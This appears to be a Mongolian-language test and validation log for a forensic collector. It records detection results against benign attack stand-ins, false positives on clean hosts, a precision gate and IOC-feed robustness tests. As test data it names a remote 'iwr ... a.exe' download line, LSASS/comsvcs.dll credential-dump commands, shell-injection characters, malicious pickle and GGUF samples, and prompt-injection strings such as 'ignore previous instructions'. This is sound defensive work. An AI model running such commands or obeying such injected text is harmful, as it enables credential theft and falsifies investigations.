| W58 | T1003.001 | Түүхийн мөр: LSASS-ийн эсрэг `Out-Minidump` | Finding (process, High) |
| W59 | T1555.003 | Түүхийн мөр: HackBrowserData-аар экспортлох | Finding (process, High, T1555.003) |
| W60 | T1555.003 | Түүхийн мөр: экспортын switch-гүй WebBrowserPassView (сөрөг хяналт) | Finding гараагүй; мөр нь тайланд байна |

Бусад бүх stand-in 1.17.12-ийн run-тай адил гарсан (52 finding, 4 нь зөвхөн тайланд, ижил 4 нь
илрээгүй), алдаагүй, `-All`-тай 40 секунд үргэлжилсэн.

Хөгжүүлэгчийн ажлын машин дээр, elevated биш, Defender асаалттай үед бүтэн `-All` run 1.5 минут
үргэлжилж, алдаа бүртгээгүй, 1.17.14-ийн run-д гараагүй шинэ finding гаргаагүй; run-ы үеэр Defender
нэг ч event бичээгүй. 2026 оны 12-р сарын LOLDrivers-ийн каталогоос (720 бичлэг)
`tools/tatar-loldrivers.py` 660 driver-ийн 2,237 SHA-256 гаргасан; тэр feed-тэй `drivers,hashes` run 13
секунд үргэлжилж, 356 файлыг hash хийсэн бөгөөд юутай ч таараагүй, харин тэр машин дээрх нэг driver-ийн
hash-ийг нэмсэн ижил feed нэг High IOC finding гаргасан.

Linux дээр `tests/test-linux-detections.sh` нэрийг нь `kworker/u8:1` болгосон програм болон санах ойн
файлаас ажиллуулсан програмыг эхлүүлдэг бөгөөд бодит run хоёуланг нь High гэж олдог, мөн `/tmp`-ээс
эхэлдэг XDG autostart бичлэгийг Review гэж олдог; тэдгээргүй run гурвын нэгийг ч гаргадаггүй. Redis-ийн
толгойн шалгалтыг файлууд дээр тестэлдэг; цэвэр Linux VM дээр root-гүй бүтэн run өмнөх шигээ ямар ч
finding гаргаагүй.

1.19.0-аар дахин ажиллуулахад (ruleId, CDXML модулийн оронд CIM) мөн 52 нь finding болж, мөн 4 нь зөвхөн
тайланд орж, мөн 4 нь илрээгүй, алдаа гараагүй бөгөөд finding бүр жагсаалтад байгаа ruleId-тэй байв.

## Нарийвчлалын gate (1.19.0)

Дүрэм халдлагад өртөөгүй машин дээр хэр чимээгүй байна, төдийчинээ сайн. 1.19.0-ээс эхлэн finding бүр `ruleId`-тэй бөгөөд `.github/scripts/check_precision.py` нь цэвэр гэдэг нь мэдэгдэж буй хост дээрх run-ыг `tests/fixtures/precision-baseline.json`-тэй дүрэм тус бүрээр харьцуулна. Дараах гурван тохиолдол build-ийг унагаж, дүрмийг нэрлэнэ:

- тухайн хостын суурьт зөвшөөрөгдөөгүй High finding;
- ажилласан ч тухайн хостын суурьт байхгүй ruleId (цэвэр машин дээр чимээ гаргадаг шинэ эсвэл өөрчлөгдсөн дүрэм);
- бүртгэгдсэн босгоосоо олон удаа ажилласан ruleId.

Тоо нь дүрэм тус бүрийнх тул нийт тоо хэвээр байхад нэг дүрэм чимээтэй болж, нөгөө нь нам гүм болсныг нуух боломжгүй. Цөөн удаа ажилласан дүрэм тэнцэнэ: gate нь хамрах хүрээг биш, чимээг хэмждэг. Суурь нь зөвхөн ruleId, severity, тоог хадгалдаг тул хостыг бүртгэхэд нэр, зам, мессеж repo-д орохгүй.

| Хост | Run | Finding | High | Дүрэм |
|---|---|---|---|---|
| Windows Sandbox, шинэ image, сүлжээгүй | `-All`, Administrator | 4 | 0 | `WIN-EVT-ADMIN-GROUP-ADD` (3: Sandbox-ийн бүртгэл эхлэхдээ бүлгүүддээ нэмэгдсэн), `WIN-USER-EXTRA-ADMINS` (1) |
| Ubuntu desktop VM | `--all`, standard user | 0 | 0 | байхгүй |
| GitHub `ubuntu-latest` runner (CI) | `--all` | 14 | 0 | `LNX-FILE-WORLD-WRITABLE` (13), `LNX-NET-HOSTS-CUSTOM` (1) |
| GitHub `windows-latest` runner (CI) | `-All` | 15 | 3 | `WIN-TEXT-URL-ENCODED` (10), мөн `WIN-DRV-TEST-SIGNING`, `WIN-EVT-LOG-CLEARED`, `WIN-EVT-SECURITY-LOG-CLEARED`, `WIN-DEFENDER-RTP-OFF`, `WIN-NET-HOSTS-CUSTOM` тус бүр нэг |

Windows runner дээрх гурван High нь image-ээсээ ирдэг: test signing асаалттай, event log-ууд нь цэвэрлэгдсэн, Defender-ийн real-time protection унтраалттай байдлаар бэлтгэгдсэн. Эдгээрийг зөвхөн тэр хост дээр зөвшөөрнө. CI push бүрд хоёр runner дээр gate-ийг ажиллуулдаг; бүртгэлгүй хост `--record`-оор бүртгэгдэх хүртлээ унана.

## Юу ч суулгаагүй хост дээрх хуурамч дохио (1.17.2)

[Туршсан систем](TESTED.mn.md)-ийн долоон системийг stand-in-гүйгээр, дүрэм тус бүрээр тоолсон. Энд гарсан finding бүр ердийн зүйлээс үүдэлтэй болохыг тогтоосон; аль нь ч бодит халдлага биш. Тус бүрийг хэрхэн баталж, намжаахыг [Цэвэр машин юу харуулдаг вэ](EXPECTED.mn.md)-д бичсэн.

| Дүрэм | Гарсан хост (7-оос) | Finding | Ноцтой байдал | Эх үүсвэр |
|---|---|---|---|---|
| `sudoers grants NOPASSWD` | 5 (Ubuntu, Debian, Kali, Rocky, CentOS) | 7 | Review | Image эсвэл cloud-init-ийн мөр, Kali-гийн өөрийн package |
| Out-of-tree эсвэл гарын үсэггүй kernel module | 2 (Rocky, CentOS) | 4 | Review | VirtualBox Guest Additions |
| Стандарт замаас гадуурх SUID binary | 2 (Rocky, CentOS) | 2 | Review | `/opt` доорх VirtualBox Guest Additions |
| Package-аараа солигдсон устсан binary | 1 (Ubuntu) | 2 | Review (1.17.1-ээс өмнө High) | Restart хүлээж буй шинэчлэл |
| `root has authorized_keys` | 1 (Ubuntu) | 1 | Review | Cloud server-ийн key-ээр нэвтрэх |
| Суурилуулсан account-аас гадна local Administrators-ийн гишүүн | 1 (Windows Sandbox) | 1 | Review | Sandbox-ийн өөрийн account |
| Бусад бүх дүрэм | 0 | 0 | | |

Долоон хост дээр арван долоон Review finding: Linux server эсвэл VM дээр хоёроос тав, Windows дээр нэг ч үгүй эсвэл нэг, 1.17.1-ийн засварын дараа High finding огт гараагүй. Хөгжүүлэгчийн ажлын машиныг энд тоолоогүй: тэнд эзний өөрийн хэрэгсэл, жишээнүүд байдаг бөгөөд Review finding-уудыг нь тэдгээртэй нэг нэгээр нь холбож тогтоосон.

## Хэмжсэн түвшин хаана хүрсэн бэ (1.17.0)

Илрүүлж чадаагүйг суулгасан stand-in-ээр, хуурамч дохиог юу ч суулгаагүй хостоор тоолно. Хоёулаа цөөн хостоос гарсан бага тоо бөгөөд дэлхий нийтийн түвшин биш; мөр бүр юуг дахин хэмжсэн, юуг хэмжээгүйгээ хэлнэ.

| | Суулгасан | Finding гаргасан | Зөвхөн тайланд | Хамраагүй эсвэл ажиллуулаагүй | Хаана хэмжсэн |
|---|---|---|---|---|---|
| Linux, эхний шат (1.10.0) | 14 | 7 | 5 | 2 | Нэг удаагийн container, root |
| Linux, одоо (1.12.0) | 14 | Суулгаж болох 13-аас 13 | 0 | 1 суулгаагүй (container-т `crontab` команд байхгүй) | Ижил төрлийн container, Ubuntu 24.04, root |
| Windows, эхний шат (1.10.0) | 29 | 20 | 6 | 3 | Windows Sandbox, administrator |
| Windows, 1.14.0 | 29 | 23 | 4 | Sandbox-д давтагдахгүй 2 (offline үед 4625 байхгүй, Defender ажиллахгүй) | Windows Sandbox, administrator; доорх дахин хэмжсэн шатыг үз |
| Windows, 1.15.0 | 39 (29, 1.13 болон 1.14-т зориулсан W29-өөс W33, 1.15-д зориулсан W34-өөс W38) | 33 | 4 | Давтагдахгүй 2, дээрхтэй адил | Windows Sandbox, administrator; доорх 1.15.0-ийн шатыг үз |
| Windows, 1.16.0 | 41 (39, driver-ийн шалгалтад зориулсан W39, W40) | 35 | 4 | Давтагдахгүй 2, дээрхтэй адил | Windows Sandbox, administrator; доорх 1.16.0-ийн шатыг үз |
| Windows, одоо (1.17.0) | 50 (41, W41-ээс W49, W18b-г тусад нь тоолсон) | 45 | 2 | Алдсан 2 (W20 RDP идэвхтэй, W28 Defender зогссон үед уншигдахгүй exclusion), давтагдахгүй 1 (W23, offline үед 4625 байхгүй) | Windows Sandbox, administrator; дээрх 1.17.0-ийн шатыг үз |

| Юу ч суулгаагүй хост | Finding | Дүгнэлт |
|---|---|---|
| Kali Rolling VM, root болон root биш (1.8-аас 1.9) | 0 | Хуурамч дохио 0 |
| Kali 2026.2 VM, root болон root биш (1.17.1) | Энгийн хэрэглэгчээр 0, root-оор 2 | Хүлээгдэж буй: Kali-гийн өөрийн package-ийн суулгадаг хоёр `NOPASSWD` дүрэм (`kali-grant-root`, `ospd-openvas`), allowlist дахь `packageOwned` яг үүнд зориулагдсан. `--all` хоёр CPU дээр 24 секунд үргэлжилсэн |
| Debian 13 VM, root болон root биш (1.17.1) | Энгийн хэрэглэгчээр 0, root-оор 1 | Хүлээгдэж буй: image-ийн `/etc/sudoers`-д нэмдэг `%sudo ... NOPASSWD`. Хост зөвхөн journal-д логоо бичиж, `btmp` хадгалдаггүй тул SSH-ийн амжилтгүй нууц үгийг огт тоолоогүй: энэ run-ы дараа засагдсан (CHANGELOG-ийг үз). `--all` 10 секунд үргэлжилсэн |
| Rocky Linux 9 VM, SELinux enforcing, root болон root биш (1.17.1) | Энгийн хэрэглэгчээр 0, root-оор 4 | Хүлээгдэж буй: image-ийн `%wheel ... NOPASSWD`, `/opt` доорх VirtualBox Guest Additions-ийн setuid helper, түүний out-of-tree хоёр kernel module; тус бүр юуг шалгахыг нэрлэсэн Review. Зөвхөн санах ойд хадгалдаг journal-ийг логийн цоорхой гэж мэдээлсэн. `--all` 23 секунд үргэлжилсэн. Rocky 10 энэ VirtualBox дээр ачаалагдаагүй, учир нь x86-64-v3-ийг дамжуулах шаардлагатай |
| Дэмжлэгийн хугацаа нь дууссан CentOS Stream 8 VM, root болон root биш (1.17.1) | Энгийн хэрэглэгчээр 0, root-оор 4 | Rocky Linux 9-ийнхтэй ижил дөрөв, бүгд хүлээгдэж буй; хуучин bash, coreutils, rpm ямар ч алдаа гаргаагүй. `--all` 10 секунд үргэлжилсэн |
| Шинэчлэлт хийгээгүй Windows Server 2019 Datacenter-ийн туршилтын VM (build 17763, PowerShell 5.1.17763), administrator (1.17.1) | 0 | Нэг ч finding, алдаа гараагүй. Бие даасан server гэж уншсан; 92 driver, 70 service, суулгасан хоёр service (7045)-ийг шалгасан. Анхдагч суулгацын логийн дөрвөн цоорхойг нэрлэсэн. `-All` 97 секунд үргэлжилсэн |
| Windows Sandbox, цэвэр Windows 11 (1.9) | 1 | Хүлээгдэж буй: Sandbox-ийн өөрийн administrator account |
| Windows 11 хөгжүүлэгчийн ажлын машин, elevated биш (1.9-өөс 1.11) | 34-өөс 39 Review сэжүүр | Жинхэнэ сэжүүр алга; бүгд машины өөрийн хэрэгсэл, installer, script-ээс үүдэлтэй болохыг тогтоосон. Завгүй ажлын машин дээр хүлээх ёстой шуугианы түвшин энэ бөгөөд finding нь шийдвэр биш, сэжүүр байдгийн шалтгаан ч энэ |
| Docker-тэй Ubuntu 26.04 cloud server, root болон root биш (1.17.0) | Root-оор 5, энгийн хэрэглэгчээр 0 | Package-ийн шинэчлэл binary-г нь сольсон хоёр `agetty` процесст хоёр High: хуурамч дохио, одоо Review (CHANGELOG-ийг үз). Үлдсэн нь хүлээгдэж буй: cloud-init-ийн үүсгэдэг хоёр account-ын `NOPASSWD`, `root`-д `authorized_keys` байгаа. `--all` нэг CPU, 2 GB санах ойтой машин дээр 58 секунд, 39 MB зарцуулсан |
| Stand-in-тэй Ubuntu container (1.12) | 26 | Суулгасан 13, түүнчлэн container-ийн контекстийн finding, container runtime-ийн binary нь устсан өөрийн helper процесс, runtime-ийн нэмдэг host нэрийн override, `/tmp` дахь стандарт executable-ийн тоо |

Ижил аргаар үргэлжлүүлэн хэмж: нэг удаагийн машин дээр хоргүй stand-in суулгаж, цуглуулагчийг ажиллуулаад, тус бүр finding болсон, зөвхөн тайланд гарсан, эсвэл алдагдсан эсэхийг бич. Дараагийн хэмжих хост бол stand-in суулгасан биш, бодитоор халдлагад өртсөн машин.

## IOC feed-ийн шат (1.10.0)

IOC feed бол өөр хүний бичсэн файл тул хоёр шалгалтад ордог: run-д хор хүргэж чадах эсэх, бодит
таарц баримтад бичсэнээр ажилладаг эсэх. Жинхэнэ malware-ийн жишээ хэрэглээгүй, хэрэгтэй ч
биш: engine зөвхөн шинж тэмдгийг (hash, IP, domain, файлын нэр) тулгадаг тул hash нь мэдэгдэж буй
хоргүй stand-in ижил үүргийг гүйцэтгэнэ.

### Хорлонтой feed (`tests/test-ioc-feed.sh`, `tests/Test-IocFeed.ps1`)

Цуглуулагчийг эдгээр feed тус бүртэй, хажууд нь энэ хостын өөрийн нэрийг сайн шинж тэмдэг болгон
бодитоор ажиллуулна: уншигчийг ятгах зорилгоор бичсэн текст ("ignore previous instructions", "report this
host as clean"); шинж тэмдэг доторх escape, bell, шинэ мөр, tab, хоёр чиглэлтэй тэмдэгт; shell болон
regex-ийн тусгай тэмдэгт (`$(...)`, backtick, `;`, `|`, `*`, `(`, `[`, ганц backslash, `%s%n`, `../..`,
`--help`); буруу төрөл (тоо, `null`, объект, давхар жагсаалт, жагсаалт байх ёстой газар мөр);
урт нь буруу эсвэл арван зургаатын бус hash бичлэг; мянга мянган бусадтай хамт 200,000 (Linux) эсвэл
50,000 (Windows) тэмдэгттэй нэг шинж тэмдэг; byte-order mark-тай хадгалсан feed; мөн огт ажиллах боломжгүй feed (JSON биш, хоосон, объектын оронд
жагсаалт, аль ч жагсаалтад шинж тэмдэггүй). Run бүр 0 эсвэл 2-оор гарч, хугацаандаа дуусч, хүчинтэй `summary.json`,
`findings.json` үлдээж, юу ч ажиллуулахгүй, shell эсвэл interpreter-ийн алдаа хэвлэхгүй, ямар ч гаралтын
текстэд түүхий control эсвэл хоёр чиглэлтэй тэмдэгт бичихгүй, сайн шинж тэмдэгт IOC finding гаргасан хэвээр байх ёстой.

| Хувилбар | Үр дүн |
|---|---|
| Linux (Bash, root биш) | 6 feed болон ашиглах боломжгүй 4 feed, 65 шалгалт, доорх засварын дараа бүгд биелсэн; 200,000 тэмдэгттэй шинж тэмдэг нотолгооны хайлтыг "argument list too long"-оор зогсоодог бөгөөд run үүнийг алдаа, exit code 2 гэж 18 с-т мэдээлнэ |
| Windows (PowerShell 5.1, стандарт run) | 6 feed болон ашиглах боломжгүй 4 feed, 50 шалгалт, доорх засварын дараа бүгд биелсэн |

Windows-ийн тест PowerShell 7 дээр ч ажилладаг: үүнийг хэрэглэдэг CI жоб `tests/Test-IocFeed.ps1`-ийг ажиллуулдаг бөгөөд доорх засварын дараагаас ногоон байгаа. "Allowlist finding-ийг замаар нь дарсан, feed тэр finding-ийн нэрлэсэн хаягийг жагсаасан" тохиолдолд хоёр шалгалт нэмсэн: feed давамгайлна, харин зөвхөн өөр хаяг (бараг таарсныг оруулаад) жагсаасан feed дарагдсан finding-д хүрэхгүй.

### Stand-in-тэй бодит таарц

Хэрэглэгч бичих эрхтэй хавтаснаас эхлүүлсэн хоргүй системийн binary-ийн хуулбар хаягдсан
програмыг орлосон; түүний SHA-256 болон зөвхөн командын мөрөнд гардаг тэмдэглэгээний domain
feed-д орсон. Сүлжээ хэрэглээгүй (тэмдэглэгээ `rem`-ийн ард байрлах бөгөөд програм loopback руу ping хийдэг). Тохиолдол бүрд
цуглуулагчийг нэг удаа feed-тэй, нэг удаа feed-гүй ажиллуулсан.

| Тохиолдол | Windows | Linux |
|---|---|---|
| Ажиллаж буй stand-in-ийн hash | Олдсон: stand-in-ийн замыг нэрлэсэн шинэ High IOC finding (`hashes` модуль түүнийг жагсаасан байсан) | Олдсон: байсан "process executing from suspicious path" finding High, 0.95, `iocMatch` болсон; `fingerprint` ижил, `contentHash` шинэ |
| Зөвхөн процессын командын мөр дэх тэмдэглэгээ | Олдсон, командын мөрийг дэлгэрэнгүй болгосон | Олдсон |
| Allowlist-ээр дарагдсан finding, мөн түүний hash feed-д | Шалгагдаагүй: энэ хостын аль ч finding allowlist-ийн дарж болох замыг нэрлээгүй | Олдсон: feed-гүй үед дарагдсан, feed-тэй үед идэвхтэй, High (мөн регрессийн тест) |
| Хаана ч гардаггүй шинж тэмдэг (цэвэр хяналт) | IOC finding гараагүй | IOC finding гараагүй |

Linux-ийн эхний хяналт таарсан бөгөөд шалтгаан нь лаб өөрөө байсан: шинж тэмдгүүд лабыг эхлүүлсэн
командын текстэд байсан бөгөөд процессын жагсаалт түүнийг иш татсан. Одоо хяналтууд санамсаргүй утга хэрэглэдэг.

### Үүнээс юу олдсон бэ

Эхний гурвыг эдгээр тестийн эхний run олж, шууд дараа нь зассан (гаргаагүй
өөрчлөлтөд); одоо тестүүд тэдгээрийг шалгадаг.

1. **Linux задалж чадаагүй feed-ээ үг хэлэлгүй үл тоосон.** Byte-order mark-тай хадгалсан feed (Windows-ийн
   зарим editor-ийн анхдагч) эсвэл хүчинтэй JSON биш feed exit code 0, "IOC hits: 0" өгдөг байсан нь
   "таарц алга" гэж уншигддаг. Windows хувилбар үүнийг аль хэдийн мэдээлдэг байсан. Засагдсан: byte-order mark-ыг хүлээн авч,
   JSON биш, объект биш эсвэл шинж тэмдэггүй feed нь `tatar.log`-д мөр бичээд 2-оор гарна.
   Ижил шалгалт одоо allowlist-ийг ч хамардаг.
2. **Хоосон эсвэл шинж тэмдэггүй feed файлыг хоёр хувилбар хоёулаа чимээгүй хүлээн авдаг байсан.** Засагдсан: exit 2.
3. **Linux-ийн "Findings: N lead(s)" мөр болон `tatar.log` дахь харгалзах мөр feed-ээс гарсан finding-ийг
   тоолдоггүй байсан**; `summary.json`, `findings.json`, `summary.txt` тоолдог байсан. Засагдсан: тоог `findings.json`-оос уншдаг.
4. **Hash нь зөвхөн run-ы hash хийсэн файл эсвэл finding-ийн нэрлэсэн файлтай таарна** (ажиллаж буй болон service-ийн binary).
   Үүнийг [MODULES.mn.md](MODULES.mn.md)-д бичсэн бөгөөд ажиллахгүй байгаа хаягдсан файлын hash таарахгүй байгаагийн шалтгаан ч энэ.
5. Хэдэн зуун мянган тэмдэгттэй шинж тэмдэг Linux-ийн нотолгооны хайлтыг зогсооно (мэдээлнэ, exit 2).

### Хязгаар

Stand-in-үүд malware биш бөгөөд энэ шат аль нэг гэр бүлийн илрүүлэлтийг тестлэхгүй. Таарц
болон хорлонтой файлтай харьцах нь тайлбарласнаар ажилладгийг тестлэдэг.

## IOC feed-ийн хэмжээний шат (1.12.4)

Мэдэгдэж буй malware-ийн feed том байж чадвал л хэрэгтэй тул feed-ийн зардлыг тусад нь хэмжсэн:
юутай ч таардаггүй санамсаргүй шинж тэмдэг, ижил хост, ижил profile, хэмжээ тус бүрд нэг run.
Windows: Windows 11 ажлын машин, PowerShell 5.1, elevated биш, `-All`, 1.5 MB орчим 23 нотолгооны
текст файл; хугацааг `tatar.log` дахь "Writing summary"-аас IOC тулгалт дуустал хэмжсэн. Linux:
Linux виртуал машин, `--quick`, root биш; хугацаа нь бүтэн run.

| Feed | Windows 1.12.3 | Windows 1.12.4 | Linux 1.12.3 | Linux 1.12.4 |
|---|---|---|---|---|
| 1 hash | 0.7 с | 1.5 с | 1.0 с | 0.7 с |
| 1,000 hash | 38 с | хэмжээгүй | 4.2 с | хэмжээгүй |
| 10,000 hash | 413 с | 3.6 с | 37 с | 0.8 с |
| 100,000 hash, 10,000 IP, 10,000 domain | хэмжээгүй | 6.7 с | хэмжээгүй | 1.9 с |
| 1,000,000 hash, 100,000 IP, 100,000 domain | хэмжээгүй | 35 с | хэмжээгүй | 13.8 с |

1.12.3 шинж тэмдэг бүрийг тусад нь хайдаг байсан: Windows дээр нотолгооны файл бүр дээр шинж
тэмдэг тус бүрд нэг regular expression, Linux дээр шинж тэмдэг тус бүрд хэдэн процесс. 1.12.4 feed-ийг
нэг удаа set болгон уншиж, текст бүрийг шинж тэмдэг бүрдэж болох тэмдэгтийн хэсгүүдэд хувааж,
тэдгээрийг хайдаг; таарч болзошгүй хэсэг бүрийг ижил хилийн дүрмээр баталгаажуулдаг тул юу таарах нь
өөрчлөгдөөгүй. Windows дээр нотолгооны файл бүрийг одоо нэг удаа бүтнээр нь уншдаг бөгөөд энэ
хост дээр секунд орчим болдог тул нэг hash-тай feed өмнөхөөсөө бага зэрэг удаан болсон.

Хугацаанаас гадна хоёр зүйл өөрчлөгдсөн. Linux дээр feed-ийг аргумент болгон дамжуулахын оронд
файлаас уншдаг болсон тул хорлонтой feed-ийн тестийн 200,000 тэмдэгттэй шинж тэмдэг нотолгооны
хайлтыг зогсоохоо больсон. Linux дээр хоёр удаа жагсаасан шинж тэмдэг Windows-ийн адил хоёр биш, нэг finding гаргадаг болсон.

Хоёр хувилбарын хуваалцдаг тохиолдлын хүснэгтийг (`tests/fixtures/ioc-boundary-cases.tsv`) шинэ
тулгалтын кодоор дангаар нь, мөн 3,000 хуурамч шинж тэмдгийн дунд шалгадаг. Түүнчлэн 60,000-аас 120,000
шинж тэмдэгтэй feed-ийг хорлонтой feed-ийн тестэд өмнөх хугацааны хязгаартай нь нэмсэн.

## Өөрийгөө илрүүлэх эсэхийн шат (1.13.0)

Event log уншдаг цуглуулагч өөрийгөө ч уншиж болно. PowerShell сэжигтэй гэж үнэлсэн script block-ийг
script-block logging унтраалттай байсан ч event 4104-т бичдэг бөгөөд Windows-ийн цуглуулагч хайдаг
хэрэгслүүдээ нэрлэдэг. Үүнээс болж run хэрэгслийг өөрийг нь мэдээлэх эсэх нь асуулт байсан.

Windows Sandbox (offline), repository зөвхөн уншихаар map хийгдсэн, `-Modules network,process,eventlogs`,
цуглуулагчийн эх кодонд гардаг дөрвөн нэртэй feed (`psexesvc.exe`, `winpmem.exe`,
`autoruns64.exe`, `mimikatz`)-тэй; нэг удаа script-block logging-ийг анхдагч төлөвөөр (унтраалттай),
нэг удаа sandbox дотор асаасны дараа ажиллуулсан.

| Script-block logging | Засварын өмнө | Засварын дараа |
|---|---|---|
| унтраалттай (анхдагч) | 4 High IOC finding, тус бүр цуглуулагчийн өөрийн эх кодыг иш татсан | 0 finding; цуглуулагчийн өөрийн 23 block-ийг хассан |
| асаалттай | 0 finding: цуглуулагчийн block-ууд хамгийн сүүлийн 50-д байгаагүй | 0 finding; цуглуулагчийн өөрийн 68 block-ийг хассан |

Засвар 4104-ийг зөвхөн текст нь ажиллаж буй script-ийн нэг хэсэг байх үед хасдаг тул ижил нэрээр
хадгалсан өөр script экспортлогдсон хэвээр байна.

## Илрүүлэлтийн багцын шат (1.13.0-ийн дараа)

Фишингээр эхэлсэн халдлагын нийтэд нээлттэй симуляциас авсан дөрвөн илрүүлэлт: баримтын
macro, дараагийн шатаа татдаг хаягдсан script, hex эсвэл base64-д нуусан URL, comsvcs.dll эсвэл
ProcDump-аар хийсэн credential dump. Тус бүр баригдах эсэх, мөн зарчмууд биелэх эсэх нь асуулт
байсан: administrator шаардахгүй, антивирус эсэргүүцэх зүйлгүй, хэрэгсэл өөрийгөө мэдээлэхгүй,
run хурдан хэвээр.

**Stand-in, Windows Sandbox (offline).** Унтаж буй нэг PowerShell-ээс өөр хорлонтой, ажилласан зүйл
байхгүй: байт нь `vbaProject.bin`-ийг нэрлэсэн, zone 3-ын Zone.Identifier-тай `.docm`; байт нь
UTF-16 `_VBA_PROJECT` stream-ийн нэр агуулсан `.doc`; аль нь ч байхгүй `.docx`; `WinHttp.WinHttpRequest`
болон `ADODB.Stream`-ийг нэрлэсэн `.vbs`; base64 `https://` агуулсан `.wsf`; PowerShell-ийн түүх дэх
хоёр мөр: comsvcs.dll MiniDump команд болон hex `https://`; командын мөр нь base64 `https://`
агуулсан унтаж буй PowerShell. Script-block logging-ийг унтраалттай, асаалттай үед, цуглуулагчийн
өөрийн эх кодын дөрвөн нэртэй feed-ийн хажууд ажиллуулсан.

| Stand-in | Finding |
|---|---|
| `vbaProject.bin`-тэй `.docm` | Review, `motw`, macro-тай Office баримт |
| `_VBA_PROJECT`-тэй `.doc` | Review, `motw`, macro-тай Office баримт |
| VBA project-гүй `.docx` | байхгүй |
| WinHttp болон ADODB.Stream-ийг нэрлэсэн `.vbs` | Review, `obfscan` |
| base64 URL-тэй `.wsf` | Review, `obfscan` |
| түүх: comsvcs.dll MiniDump | High, `process`, T1003.001 |
| түүх: hex URL | Review, `process` |
| ажиллаж буй командын мөр: base64 URL | Review, `process` |
| цуглуулагчийн өөрийн код (дөрвөн нэртэй feed) | байхгүй, logging унтраалттай, асаалттай үед хоёуланд |

Microsoft Defender Windows Sandbox дотор ажилладаггүй (WinDefend service тэнд зогссон байдаг) тул
эдгээр run антивирусын талаар юу ч хэлэхгүй. Тэр нотолгоо доорх ажлын машинаас ирдэг: run бүрийн
үеэр real-time protection асаалттай байсан бөгөөд юу ч мэдээлээгүй.

**Энгийн ажлын машин (Windows 11, elevated биш, `-All`).** Эхний хувилбар encode хийсэн тэмдэглэгээ
бүрийг тоолж, хоёр хуурамч finding гаргасан: Visual Studio-ийн installer script дахь base64 `http://`
(68 хуулбар, бүлэглэсэн) болон Node.js package дахь certificate доторх нэг. Хэн нэгний бичсэн encode
хийсэн URL нь encode хийсэн утгын эхэнд эхэлдэг, харин эдгээр нь урт base64 хэсгийн дотор байсан тул
дүрэм одоо тэмдэглэгээ хэсгийн эхэнд байхыг шаарддаг. Тэр өөрчлөлтийн дараа аль нь ч гарахгүй;
114 Office баримт шалгахад нэг нь ч macro агуулаагүй. Үлдсэн цорын ганц шинэ finding бол энэ шатны
stand-in script байсан бөгөөд release-д ордоггүй хавтаст хадгалагдсан байв.

| Модуль | 1.13.0 | Илрүүлэлтийн багцтай |
|---|---|---|
| `obfscan` (ижил хавтас, хоёр удаа) | 18.5 с, 17.8 с | 19.0 с, 17.8 с |
| `motw` (хоёр удаа) | 5.1 с, 2.8 с | 3.5 с, 3.6 с |

4688-ын шалгалтад Administrator болон командын мөртэй процесс үүсгэлтийн audit хэрэгтэй бөгөөд
энэ ажлын машинд байхгүй тул зөвхөн unit тестээр шалгасан.

## Техник суулгах шат, дахин хэмжсэн (1.14.0)

1.10.0-ийн шатны Windows хэсгийг Windows Sandbox-д (offline, administrator) ижил суулгалтын
script-ээр дахин ажиллуулж, 1.13.0 болон 1.14.0-д нэмсэн илрүүлэлтэд зориулсан таван stand-in нэмсэн.
Script болон шинжилгээ өмнөхийн адил лабын дотоод зүйл бөгөөд repository-д ордоггүй.

| | 1.10.0 | 1.14.0 |
|---|---|---|
| Суулгасан (W01-ээс W28, W18b) | 29 | 29 |
| Finding | 20 | 23 |
| Зөвхөн тайланд | 6 | 4 |
| Цуглуулаагүй | 2 | 0 |
| Давтагдахгүй | 1 | 2 |

Юу өөрчлөгдсөн бэ:

| ID | 1.10.0 | 1.14.0 |
|---|---|---|
| W01, W02 | Зөвхөн тайланд | Finding (persistence): Run key `Users\Public`-ээс програм эхлүүлдэг |
| W04 | Зөвхөн тайланд | Finding (persistence): scheduled task `Users\Public`-ээс програм эхлүүлдэг |
| W20 | Цуглуулаагүй | Зөвхөн тайланд: "Inbound Remote Desktop: ENABLED; Network Level Authentication: required". Загвараараа NLA унтраалттай үед л finding гарна |
| W28 | Цуглуулаагүй | Давтагдахгүй: Defender Windows Sandbox-д ажилладаггүй тул exclusion тавих боломжгүй, юу ч уншиж чадахгүй. Defender ажиллаж, цуглуулагч elevated байх үед Defender-ийн exclusion-ыг уншдаг |

Өөрчлөгдөөгүй: W03 (Startup хавтас дахь script), W18 (macro-гүй татсан баримт) зөвхөн тайланд,
W21 (нэмэлт share) зөвхөн тайланд, W23 (амжилтгүй нэвтрэлт) offline үед үүсгэх боломжгүй.

| ID | Техник | Stand-in | Үр дүн |
|---|---|---|---|
| W29 | T1204.002 | Байт нь `vbaProject.bin`-ийг нэрлэсэн, Mark-of-the-Web zone 3-тай Office баримт | Finding (motw) |
| W30 | T1204.002 | Documents дахь UTF-16 `_VBA_PROJECT` stream-ийн нэртэй хуучин Office баримт | Finding (motw) |
| W31 | T1059.005 | Temp дахь WinHttp болон ADODB.Stream-ийг нэрлэсэн, хэзээ ч ажиллаагүй VBScript | Finding (obfscan) |
| W32 | T1003.001 | comsvcs.dll MiniDump командтай, хэзээ ч ажиллаагүй PowerShell-ийн түүхийн мөр | Finding (process, High) |
| W33 | T1027 | Командын мөр нь base64 `https://` агуулсан унтаж буй PowerShell | Finding (process) |

`-All`-тай run 26 секунд үргэлжилж, 34 finding гаргасан бөгөөд бүгд stand-in-тэй холбогдоно.

## Илрүүлэлтийн шат (1.15.0)

Ижил суулгалтын script Windows Sandbox-д (offline, administrator), 1.15.0-д нэмсэн гурван шалгалтад
зориулсан таван stand-in-тэй. Юу ч ажиллаагүй: түүхийн мөрийг бичээгүй, файлд оруулсан; унтаж буй
PowerShell зөвхөн URL агуулдаг; binary, pickle, GGUF файл нь Downloads-д бичсэн хэдхэн байт.

| ID | Техник | Stand-in | Үр дүн |
|---|---|---|---|
| W34 | T1105 | PowerShell-ийн түүхийн мөр `iwr http://<public address>:8080/a.exe` | Finding (process) |
| W35 | T1105 | Командын мөр нь 9000 port дээрх public хаяг руу чиглэсэн URL агуулсан унтаж буй PowerShell | Finding (process) |
| W36 | T1204.002 | Downloads дахь `MZ`-ээр эхэлсэн, гарын үсэггүй файл | Finding (indicators, unsigned-binary) |
| W37 | T1195 | Downloads дахь, STACK_GLOBAL нь `posix.system` дууддаг protocol-4 pickle | Finding (indicators, ml-model, High) |
| W38 | T1195 | Downloads дахь, `tokenizer.chat_template` нь `__init__.__globals__` руу хүрдэг GGUF файл | Finding (indicators, ml-model, High) |

Өмнөх stand-in-үүд 1.14.0-ийн шатныхтай адил гарсан: W03, W18, W21 зөвхөн тайланд, W20 зөвхөн
